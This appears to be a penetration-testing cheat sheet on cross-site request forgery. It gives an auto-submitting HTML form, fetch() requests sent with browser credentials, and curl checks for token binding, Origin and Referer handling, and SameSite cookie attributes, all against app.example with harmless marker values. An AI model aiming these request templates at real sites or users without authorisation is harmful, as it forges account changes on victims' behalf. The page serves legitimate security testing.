---
title: CSRF
description: >-
  Browser request examples for CSRF, token binding, cookie behavior, and content-type handling.
icon: arrows-rotate
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# CSRF

## CSRF — Cheat Sheet

{% hint style="info" %}
**What is CSRF?**

Cross-Site Request Forgery makes a browser send a state-changing request using an existing login session. A successful request requires both an accepted request format and credentials that the browser actually sends; reading the response is a separate CORS question.
{% endhint %}

<details open>

<summary>Form and Navigation Requests</summary>

{% code title="Submit a profile change" overflow="wrap" %}
```html
<form id="poc" action="https://app.example/account/display-name" method="post">
  <input type="hidden" name="display_name" value="csrf-marker">
</form>
<script>document.getElementById("poc").submit()</script>
```
{% endcode %}

Use the actual parameter names and confirm the profile changes while logged in. Cross-site cookies may be excluded by SameSite.

{% code title="Multipart form submission" overflow="wrap" %}
```html
<form action="https://app.example/account/display-name" method="post" enctype="multipart/form-data">
  <input name="display_name" value="multipart-marker">
  <button>Submit</button>
</form>
```
{% endcode %}

Check whether the handler accepts this encoding without validating a session-bound token.

{% code title="Top-level navigation to a state-changing GET" overflow="wrap" %}
```html
<a href="https://app.example/settings?timezone=UTC">Open settings action</a>
```
{% endcode %}

SameSite=Lax normally permits cookies on cross-site top-level safe-method navigation. An image request has different cookie behavior.

</details>

<details open>

<summary>JavaScript Request Formats</summary>

{% code title="Send a simple form-encoded request" overflow="wrap" %}
```javascript
fetch("https://app.example/account/display-name", {
  method: "POST", credentials: "include",
  headers: {"Content-Type": "application/x-www-form-urlencoded"},
  body: new URLSearchParams({display_name: "fetch-marker"})
});
```
{% endcode %}

A simple request can be sent without preflight. The browser may block response access while the action still occurs.

{% code title="Probe permissive JSON handling" overflow="wrap" %}
```javascript
fetch("https://app.example/preferences", {
  method: "POST", credentials: "include",
  headers: {"Content-Type": "text/plain"},
  body: JSON.stringify({theme: "light"})
});
```
{% endcode %}

This matters only if the server parses JSON despite the text/plain media type.

{% code title="Check a JSON request requiring preflight" overflow="wrap" %}
```javascript
fetch("https://app.example/preferences", {
  method: "POST", credentials: "include",
  headers: {"Content-Type": "application/json"},
  body: JSON.stringify({theme: "light"})
});
```
{% endcode %}

application/json normally triggers an OPTIONS preflight. Confirm the actual POST is sent, rather than treating a preflight response as proof.

</details>

<details open>

<summary>Token and Session Controls</summary>

{% code title="Compare missing and empty tokens" overflow="wrap" %}
```bash
curl -i 'https://app.example/account/display-name' -b session-a.txt --data 'display_name=missing-token'
curl -i 'https://app.example/account/display-name' -b session-a.txt --data 'display_name=empty-token&csrf_token='
```
{% endcode %}

Use curl for server-side validation checks; it does not reproduce browser SameSite restrictions.

{% code title="Replay a token under a different session" overflow="wrap" %}
```bash
curl -i 'https://app.example/account/display-name' -b session-b.txt --data-urlencode 'display_name=binding-marker' --data-urlencode 'csrf_token=TOKEN_FROM_SESSION_A'
```
{% endcode %}

Both sessions should belong to your test accounts. Acceptance suggests missing binding, subject to how the token scheme is designed.

{% code title="Compare Origin and Referer validation" overflow="wrap" %}
```bash
curl -i 'https://app.example/account/display-name' -b session-a.txt -H 'Origin: https://other.example' -H 'Referer: https://other.example/poc' --data 'display_name=origin-marker'
```
{% endcode %}

Browser scripts cannot arbitrarily set these headers. This checks server policy before a browser proof.

{% code title="Inspect session cookie attributes" overflow="wrap" %}
```bash
curl -sS -D - -o /dev/null 'https://app.example/login'
```
{% endcode %}

Review Set-Cookie for SameSite, Secure, and scope. Token reuse alone is not a vulnerability; many valid schemes intentionally reuse session tokens.

</details>

